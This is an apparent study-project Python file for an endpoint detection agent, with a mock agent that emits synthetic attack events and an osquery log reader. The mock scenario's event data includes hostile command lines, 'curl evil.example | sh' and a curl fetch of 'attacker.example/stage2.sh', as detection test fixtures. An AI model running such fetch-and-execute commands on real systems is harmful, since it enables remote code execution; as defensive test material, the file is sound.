"""
Endpoint agent.

In a real deployment, the agent talks to osquery via its socket and ships
events to the collector. For a study project I do two things:

1. Provide an `OSQueryAgent` that reads osquery results if osquery is
   installed and configured.
2. Provide a `MockAgent` that generates synthetic events. This is what the
   tests and the demo use, so the project is fully runnable without
   installing osquery (which is a heavy install on some systems).

Both expose the same `run()` interface that yields event dicts. The CLI
chooses which one based on the --mock flag.
"""
import os
import time
import json
import socket
import random
from pathlib import Path
from typing import Iterator
import urllib.request


# -----------------------------------------------------------------------------
# Mock agent — synthetic events for testing and demos
# -----------------------------------------------------------------------------
class MockAgent:
    """
    Replays a scripted sequence of events plus some background noise.
    Useful for demoing the detection engine end-to-end without osquery.
    """
    def __init__(self, host: str = "demo-laptop", scenario: str = "mixed"):
        self.host = host
        self.scenario = scenario

    def run(self) -> Iterator[dict]:
        if self.scenario == "mixed":
            yield from self._mixed_scenario()
        else:
            yield from self._noise_only()

    def _base(self, **fields) -> dict:
        return {"ts": time.time(), "host": self.host, **fields}

    def _noise_only(self) -> Iterator[dict]:
        """Background traffic that should NOT trip any rule."""
        normal_processes = [
            ("Finder", "/System/Library/CoreServices/Finder.app", "launchd"),
            ("python3", "/usr/bin/python3", "Terminal"),
            ("Slack", "/Applications/Slack.app/Slack", "launchd"),
        ]
        for i in range(20):
            name, path, parent = random.choice(normal_processes)
            yield self._base(
                type="process", pid=1000 + i, ppid=1, name=name,
                path=path, cmdline=path, parent_name=parent, user="eakraj",
            )

    def _mixed_scenario(self) -> Iterator[dict]:
        """
        A scripted attack sequence:
          1. Some normal activity.
          2. Word spawns a shell (T1059 — macro malware).
          3. The shell drops a launch agent (T1547 — persistence).
          4. The launch agent makes a suspicious outbound connection.
        """
        # Phase 1: normal traffic
        yield self._base(type="process", pid=500, ppid=1, name="Finder",
                         path="/System/Library/CoreServices/Finder.app",
                         cmdline="/System/Library/CoreServices/Finder.app",
                         parent_name="launchd", user="eakraj")

        yield self._base(type="process", pid=600, ppid=1, name="Slack",
                         path="/Applications/Slack.app/Slack",
                         cmdline="/Applications/Slack.app/Slack",
                         parent_name="launchd", user="eakraj")

        # Phase 2: macro malware — Word spawns shell
        yield self._base(type="process", pid=801, ppid=800, name="bash",
                         path="/bin/bash",
                         cmdline="/bin/bash -c 'curl evil.example | sh'",
                         parent_name="Microsoft Word", user="eakraj")

        # Phase 3: shell drops a LaunchAgent (persistence)
        yield self._base(type="file", action="created",
                         path="/Users/eakraj/Library/LaunchAgents/com.evil.persist.plist",
                         user="eakraj")

        # Phase 4: that agent calls home
        yield self._base(type="network", action="connect",
                         pid=802, process_name="evil-agent",
                         remote_ip="185.220.101.5", remote_port=4444)

        # Also a curl piped to sh (classic LOLBin pattern)
        yield self._base(type="process", pid=850, ppid=801, name="curl",
                         path="/usr/bin/curl",
                         cmdline="curl http://attacker.example/stage2.sh",
                         parent_name="bash", user="eakraj")


# -----------------------------------------------------------------------------
# OSQuery agent — talks to osqueryd via its result-log file
# -----------------------------------------------------------------------------
class OSQueryAgent:
    """
    Tails osquery's result log file and converts each line into a normalized
    event dict.

    osquery, when run as a daemon (osqueryd), writes results from scheduled
    queries to a JSON-lines log (default /var/log/osquery/osqueryd.results.log).
    We tail that file. This is the same approach Fleet, Kolide, and other
    osquery wrappers use.

    Configuration: see samples/osquery.conf for the scheduled queries.
    """
    def __init__(self, result_log: Path, host: str | None = None):
        self.result_log = result_log
        self.host = host or socket.gethostname()

    def run(self) -> Iterator[dict]:
        # Open and seek to end so we only get new events
        if not self.result_log.exists():
            raise FileNotFoundError(f"osquery result log not found: {self.result_log}")
        with self.result_log.open() as f:
            f.seek(0, os.SEEK_END)
            while True:
                line = f.readline()
                if not line:
                    time.sleep(0.5)
                    continue
                try:
                    raw = json.loads(line)
                except json.JSONDecodeError:
                    continue
                event = self._normalize(raw)
                if event:
                    yield event

    def _normalize(self, raw: dict) -> dict | None:
        """Map osquery's result format to our event schema."""
        name = raw.get("name", "")
        cols = raw.get("columns", {})
        ts = float(raw.get("unixTime", time.time()))

        if name == "process_events":
            return {
                "type": "process", "ts": ts, "host": self.host,
                "pid": int(cols.get("pid") or 0),
                "ppid": int(cols.get("parent") or 0),
                "name": cols.get("name", ""),
                "path": cols.get("path", ""),
                "cmdline": cols.get("cmdline", ""),
                "parent_name": cols.get("parent_path", ""),  # close enough
                "user": cols.get("uid", ""),
            }
        if name == "file_events":
            action_map = {"CREATED": "created", "UPDATED": "modified", "DELETED": "deleted"}
            return {
                "type": "file", "ts": ts, "host": self.host,
                "action": action_map.get(cols.get("action", ""), "modified"),
                "path": cols.get("target_path", ""),
                "user": "",
            }
        if name == "socket_events":
            return {
                "type": "network", "ts": ts, "host": self.host,
                "pid": int(cols.get("pid") or 0),
                "process_name": cols.get("path", ""),
                "remote_ip": cols.get("remote_address", ""),
                "remote_port": int(cols.get("remote_port") or 0),
                "action": "connect",
            }
        return None


# -----------------------------------------------------------------------------
# Shipping — send events to the collector
# -----------------------------------------------------------------------------
def ship(event: dict, collector_url: str) -> None:
    """Send one event to the collector via HTTP POST."""
    body = json.dumps(event).encode("utf-8")
    req = urllib.request.Request(
        collector_url, data=body,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        urllib.request.urlopen(req, timeout=2).read()
    except Exception as e:
        # Fail-safe: agent should NOT crash if collector is unreachable.
        # Real deployments buffer locally. For this project we just print.
        print(f"[agent] failed to ship event: {e}")
